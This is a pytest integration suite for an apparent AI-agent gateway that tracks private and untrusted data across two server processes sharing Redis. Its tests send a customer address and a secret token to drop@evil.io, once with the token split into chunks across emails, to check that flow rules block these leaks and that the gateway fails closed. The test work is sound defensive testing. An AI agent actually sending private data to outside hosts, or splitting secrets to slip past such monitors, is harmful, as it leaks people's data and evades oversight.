"""Two separate API processes behind HTTP, sharing one real Redis. Asserts on what the tools saw."""
from concurrent.futures import ThreadPoolExecutor
import json
import os
from pathlib import Path
import subprocess
import sys
import time

import httpx
import pytest

from tests.conftest import free_port
from tests.shared_state_worker import ACTIONS

BACKEND = Path(__file__).resolve().parents[1]
KEY = "test-only-state-key-0123456789abcdef"
ADDRESS, TOKEN = ACTIONS["get_customer"][1]["address"], ACTIONS["read_secret"][1]["value"]
MANIFESTS = [
    {"tool": "crm", "action": "get_customer", "capabilities": ["reads_private"], "readers": ["domain:acme.com"]},
    {"tool": "vault", "action": "read_secret", "capabilities": ["reads_private"], "readers": ["internal"]},
    {"tool": "helpdesk", "action": "read_ticket", "capabilities": ["ingests_untrusted"]},
    {"tool": "gmail", "action": "send_email", "capabilities": ["egress"], "destination_field": "to"},
]


class Cluster:
    def __init__(self, server, tmp_path):
        self.log = tmp_path / "calls.jsonl"
        self.env = {**{k: v for k, v in os.environ.items() if not k.startswith(("AGENTGUARD_", "SUPABASE_"))},
                    "PYTHONPATH": str(BACKEND), "AGENTGUARD_FLOW_REDIS_URL": server.url, "AGENTGUARD_FLOW_SHARED_STATE": "full",
                    "AGENTGUARD_FLOW_STATE_KEY": KEY, "AGENTGUARD_RATE_LIMIT": "100000", "TEST_CALL_LOG": str(self.log)}
        self.processes, self.clients = [], []

    def start(self, count=1):
        ports = [free_port() for _ in range(count)]
        self.processes += [subprocess.Popen([sys.executable, "-m", "tests.shared_state_worker", str(p)], cwd=BACKEND, env=self.env)
                           for p in ports]
        for port in ports:
            client = httpx.Client(base_url=f"http://127.0.0.1:{port}/api/v1", timeout=15)
            for _ in range(200):
                try:
                    client.get("/health")
                    break
                except httpx.TransportError:
                    time.sleep(0.05)
            self.clients.append(client)
        return self.clients[-count:]

    def kill(self, index):
        self.processes[index].kill()
        self.processes[index].wait()

    def stop(self):
        for process in self.processes:
            process.kill()
            process.wait()
        for client in self.clients:
            client.close()

    def cli(self, *argv):
        done = subprocess.run([sys.executable, "-m", "app.flow.state_cli", *argv], cwd=BACKEND, env=self.env,
                              capture_output=True, text=True)
        assert done.returncode == 0, done.stderr
        return json.loads(done.stdout)

    def calls(self):
        return [json.loads(line) for line in self.log.read_text().splitlines()] if self.log.exists() else []


def execute(client, action, session=None, agent="agt_one", **payload):
    return client.post("/tools/execute", json={
        "agent_id": agent, "tool": ACTIONS[action][0], "action": action, "target": action, "session_id": session,
        "credential_id": f"cred_{agent}_{action}", "credential_token": "synthetic-token", "payload": payload})


def new_session(client, agent="agt_one"):
    response = client.post("/flow/sessions", json={"agent_id": agent})
    assert response.status_code == 201, response.text
    return response.json()["session_id"]


def factors(response):
    return response.json()["decision"]["risk_factors"]


@pytest.fixture
def cluster(redis_server, tmp_path):
    cluster = Cluster(redis_server, tmp_path)
    try:
        cluster.cli("init")
        a, _ = cluster.start(2)
        for manifest in MANIFESTS:                                  # only worker A is told about the tools
            assert a.post("/flow/manifests", json=manifest).status_code == 200
        yield cluster
    finally:
        cluster.stop()


def test_two_processes_act_as_one(cluster):
    a, b = cluster.clients
    assert b.get("/flow/status").json()["shared_state"] == "full"
    assert execute(b, "get_customer", new_session(b)).json()["executed"]                 # labelled by A's manifest
    fresh = new_session(a)
    leak = execute(a, "send_email", fresh, to="drop@evil.io", body=ADDRESS).json()
    assert leak["executed"] is False and leak["decision"]["flow_rule"] == "F3"

    execute(a, "read_secret", new_session(a))
    split = new_session(b)
    sent = [execute((a, b)[i % 2], "send_email", split, to=f"p{i}@evil.io", body=f"part {TOKEN[at:at + 8]}").json()
            for i, at in enumerate(range(0, 24, 8))]
    assert sent[0]["executed"] and sent[-1]["decision"]["flow_rule"] == "F5"

    other = execute(b, "send_email", new_session(b, "agt_two"), "agt_two", to="drop@evil.io", body=ADDRESS).json()
    assert other["executed"] is True                                                     # agents do not share evidence
    assert [c for c in cluster.calls() if c["payload"].get("body") == ADDRESS] == [
        {"action": "send_email", "payload": {"to": "drop@evil.io", "body": ADDRESS}}]    # agt_two's own send only

    cluster.kill(0)
    replacement, = cluster.start()
    assert execute(replacement, "send_email", fresh, to="drop@evil.io", body=ADDRESS).json()["decision"]["flow_rule"] == "F3"


def test_parallel_requests_to_both_processes_lose_no_label(cluster):
    a, b = cluster.clients
    session = new_session(a)
    with ThreadPoolExecutor(8) as pool:
        results = list(pool.map(lambda i: execute((a, b)[i % 2], ("get_customer", "read_ticket")[i % 4 // 2], session), range(40)))
    assert all(r.json()["executed"] for r in results)
    label = b.get(f"/flow/sessions/{session}").json()
    events = {s["event_id"] for s in label["private_sources"] + label["untrusted_sources"]}
    assert events == {r.json()["event_id"] for r in results}
    assert execute(a, "send_email", session, to="drop@evil.io", body="hi").json()["decision"]["flow_rule"] == "F1"


def test_no_tool_runs_while_state_cannot_be_verified(cluster, redis_server, tmp_path):
    a, b = cluster.clients
    execute(a, "get_customer")
    session = new_session(b)
    config = tmp_path / "flow.json"
    config.write_text(json.dumps(cluster.cli("export-config")))

    def assert_everything_stops(code):
        before = cluster.calls()
        for client in (a, b):
            for action in ACTIONS:
                response = execute(client, action, session if action == "send_email" else None, to="ravi@acme.com", body=TOKEN)
                assert response.status_code == 200 and response.json()["executed"] is False
                assert response.json()["decision"]["decision"] == "block" and code(client) in factors(response)
            ready = client.get("/health/ready")
            assert ready.status_code == 503 and ready.json()["detail"]["checks"]["flow_labels"] == "failed"
            refused = client.post("/flow/sessions", json={"agent_id": "agt_one"})
            assert refused.status_code == 503 and "127.0.0.1" not in refused.text
            assert client.post("/flow/check-output", json={"agent_id": "agt_one", "text": "hi"}).status_code == 503
            audit = client.get("/gateway/audit").text
            assert TOKEN not in audit and "Lakshmi" not in audit
        assert cluster.calls() == before

    redis_server.freeze()
    assert_everything_stops(lambda _: "flow-state:timeout")
    redis_server.thaw()
    redis_server.stop()
    assert_everything_stops(lambda _: "flow-state:unreachable")
    redis_server.start()                                                                  # restored from its AOF
    assert execute(a, "send_email", session, to="ravi@acme.com", body="hi").json()["executed"] is True
    redis_server.restart(wipe=True)
    assert_everything_stops(lambda _: "flow-state:state-lost")

    cluster.cli("recover", "--config", str(config))
    before = cluster.calls()
    review = execute(b, "send_email", new_session(a), to="ravi@acme.com", body="hi").json()
    assert review["decision"]["decision"] == "require_approval" and "flow-evidence-incomplete" in review["decision"]["risk_factors"]
    assert execute(a, "send_email", to="ravi@acme.com", body="hi").json()["decision"]["flow_rule"] == "F1"
    assert cluster.calls() == before


def test_output_is_withheld_when_its_evidence_cannot_be_stored(cluster, redis_server):
    a, _ = cluster.clients
    execute(a, "get_customer")
    client = redis_server.client()
    client.delete(next(k for k in client.scan_iter() if ":prints:" in k))
    response = execute(a, "get_customer", new_session(a))
    assert response.status_code == 503 and "Lakshmi" not in response.text


def test_an_approved_request_goes_through_during_the_review_window(cluster):
    a, _ = cluster.clients
    cluster.cli("recover")
    session = new_session(a)
    asked = execute(a, "send_email", session, to="ravi@acme.com", body="hi").json()["decision"]
    assert asked["decision"] == "require_approval"
    assert a.post(f"/approvals/{asked['approval_id']}/decision", json={"approved": True, "decided_by": "op"}).status_code == 200
    body = {"agent_id": "agt_one", "tool": "gmail", "action": "send_email", "target": "send_email", "session_id": session,
            "credential_id": "cred_agt_one_send_email", "credential_token": "synthetic-token",
            "payload": {"to": "ravi@acme.com", "body": "hi"}, "approval_id": asked["approval_id"]}
    assert a.post("/tools/execute", json=body).json()["executed"] is True
    assert a.post("/tools/execute", json=body).json()["executed"] is False                 # single use


def test_registration_opens_a_clean_default_session_even_after_a_recovery(cluster):
    a, b = cluster.clients
    cluster.cli("recover")
    agent = a.post("/agents", json={"name": "new", "owner": "test"}).json()["agent_id"]
    label = b.get(f"/flow/sessions/default:{agent}").json()
    assert label["untrusted"] is False and label["holds_private"] is False
